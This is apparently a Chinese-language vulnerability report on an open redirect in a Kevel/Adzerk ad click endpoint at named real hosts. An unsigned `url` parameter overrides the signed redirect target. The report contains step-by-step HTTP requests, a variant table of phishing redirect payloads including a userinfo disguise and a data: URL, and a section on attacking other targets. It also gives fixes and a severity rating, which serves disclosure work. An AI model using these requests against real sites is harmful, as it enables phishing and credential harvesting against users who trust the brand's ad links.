# Kevel/Adzerk 广告点击域 /r 的 url 参数未被签名覆盖 → 302 任意外站

## 0. 一句话

点击重定向端点 `/r` 对载荷 `e` 有 HMAC 签名校验（参数 `s`），但服务端还接受一个**独立的 query 参数 `url`**，
且该参数**不在签名覆盖范围内**。任何匿名者先调公开的广告决策接口拿一条合法 `e+s`，再追加 `&url=<外站>`，
即得 `302 Location: <外站>`。签名不绑定 IP / UA / Cookie / Referer。

本质：**跳转字段未被签名覆盖的参数注入**（不是签名可伪造，也不是 e 载荷可篡改）。

## 1. 前置

- 目标广告栈为 Kevel（原 Adzerk）。
  - 决策面：`POST https://<ad-server-host>/kevel/ad` —— 无鉴权，响应 `Access-Control-Allow-Origin: *`
  - 点击面：`GET https://<click-host>/r?e=<base64url JSON>&s=<sig>`
- 本例映射：`ad-server-host=geckad.com`，`click-host=kev.geckad.com`，`networkId=11401`
- 不需要任何账号 / Cookie / Token；受害者只需点击构造出的 click-host 链接
- 出网：本机有系统代理且代理会改包时用 `curl --noproxy '*'`；代理页会造成假 200/假 302，必须核对响应头

## 2. STEP 1 —— 匿名取一条合法 e+s（不需要任何凭据）

```http
POST https://geckad.com/kevel/ad HTTP/2
Content-Type: application/json

{"placements":[{"count":1,"siteId":1267711,"adTypes":[2776],"divName":"multiWinner","zoneIds":[304109],"networkId":11401}]}
```

```http
HTTP/2 200
{"user":{"key":"ue1-<REDACTED>"},
 "decisions":{"multiWinner":[{"clickUrl":"https://kev.geckad.com/r?e=eyJ2IjoiMS4xNCIs...&s=<SIG>", ...}]}}
```

`clickUrl` 就是一条带有效签名的点击链接。`e` 是 base64url 的 JSON（含 `ur`=广告主落地、`ip`=投放侧 IP 等字段），
`s` 是签名。同一接口可反复取，签名和出口 IP 无关。

## 3. STEP 2 —— 基线（原样访问）

```http
GET https://kev.geckad.com/r?e=<E>&s=<SIG> HTTP/2
Host: kev.geckad.com
```

```http
HTTP/2 302
location: https://vip.stakeclick.com/go/<uuid>
```

即：正常行为是按 `e` 里 `ur` 字段跳转。

## 4. STEP 3 —— POC：追加未签名参数改跳转目标

```http
GET https://kev.geckad.com/r?e=<同一条 E>&s=<同一条 SIG>&url=https://evil.example/phish HTTP/2
Host: kev.geckad.com
```

```http
HTTP/2 302
location: https://evil.example/phish
set-cookie: azk=...
body: Found. Redirecting to https://evil.example/phish
```

`e`/`s` 原封不动，仅多一个 `url`，跳转目标即被覆盖。签名照旧通过校验。

## 5. 变体矩阵（均实测 302 且 Location 原样输出）

| url 取值 | 返回 Location |
|---|---|
| `https://evil.example/phish` | `https://evil.example/phish` |
| `//evil.example/zz` | `//evil.example/zz` |
| `https://vip.stakeclick.com@evil.example/zz` | 同上原样（userinfo 伪装，浏览器实际去 evil.example） |
| `http://evil.example/plain-http` | `http://evil.example/plain-http` |
| `data:text/html,<script>...</script>` | `data:text/html,%3Cscript...`（现代浏览器顶层导航会拦 data:，但仍说明无白名单） |

结论：无协议白名单、无 host 白名单、无相对/绝对路径限制。

## 6. 阴性对照（必须做，否则会把「签名没用」误判进来）

| 请求 | 结果 |
|---|---|
| 篡改 `e` 内 `ur=https://evil.example`，保留原 `s` | `400 No event found on click request` |
| 删 `s` / 空 `s` / `s` 末位改一字符 | 同上 400 |
| 只带 `url=`，不带 `e`/`s` | `400` |

⇒ 签名校验真实存在且**保护 `e`**，但不保护附加的 `url` 参数。这一组对照是本条目定性的核心，
缺了它就无法排除「服务端根本没验签、只是回显」的替代解释。

## 7. 判据与常见失败原因

**成立判据（三条同时满足）**
1. 基线原 clickUrl 返回 302 到 `e.ur` 指向的广告主域；
2. 同一 e+s 追加 `&url=<外站>` 后 302 到外站；
3. 篡改 `e` 或伪造 `s` 返回 400（证明签名有效）。

**失败/误判原因**
- 代理拦截：返回代理页或注入体积，看 `-D -` 头里 `server` / `location` 与基线不一致就是它；
- 用错 host：决策面与点击面常不是同一域（本例 `geckad.com` 出链接、`kev.geckad.com` 收点击）；
- 签名已过期：`s` 有 TTL，必须现场从决策接口取；
- 拿 `302` 当最终结论而不看 `Location`：有些实现会 302 到一个仍属白名单的中间跳转页；
- 忘记带 `count/siteId/zoneIds/networkId` 或 `divName` 不匹配 → 决策响应无 `clickUrl`。

## 8. 换目标怎么打

1. 找广告栈指纹：HTML 里有 `kevel` / `adzerk` / `azk` cookie / `*.geckad.com` 式 click 域，或前端 bundle 出现 `/kevel/ad`。
2. 抓一条站内广告点击链的 `clickUrl`（比构造决策请求更快），看是否形如 `/r?e=...&s=...`。
3. 按第 4 节追加 `url=`，按第 6 节做阴性对照。
4. 同一形态的推广面：任何「主载荷签名 + 旁路 query 参数可改跳转目标」的点击/追踪/回跳端点
   （`url=` / `u=` / `redirect=` / `target=` / `to=` / `dest=`），都可能因签名覆盖不全而变成开放重定向。

## 9. 报告口径

- 可证明：未认证第三方可把受害者从品牌广告点击链 302 到任意外站（含 http、userinfo 伪装、协议相对），
  可用于钓鱼/品牌信任滥用/凭据收集跳板；签名不绑定 IP/UA/Cookie，链接可预生成、可分发。
- 不应写：会话劫持、XSS、服务器权限（本条均未成立）。
- 修复：把 `url`（及一切可影响跳转目标的参数）纳入签名/白名单校验；或仅允许相对路径与广告主域白名单；
  不要用「查询参数覆盖载荷字段」的模式。
- 定级参考：medium（无凭据、稳定可利用，但需受害者点击，且不直接触达会话/数据）。

## 10. 溯源

2026-11-18 11:45–11:52 UTC，ARTEX Linux 执行机 curl 8.x 经平台记录代理访问 `kev.geckad.com` / `geckad.com`。
两套不同决策结果（不同 e+s）均可复现；无 Cookie、普通浏览器 UA、`Referer: https://www.coingecko.com/...` 下同样生效；
出口 IP 与载荷内 `ip` 字段不同仍生效（不绑定 IP）。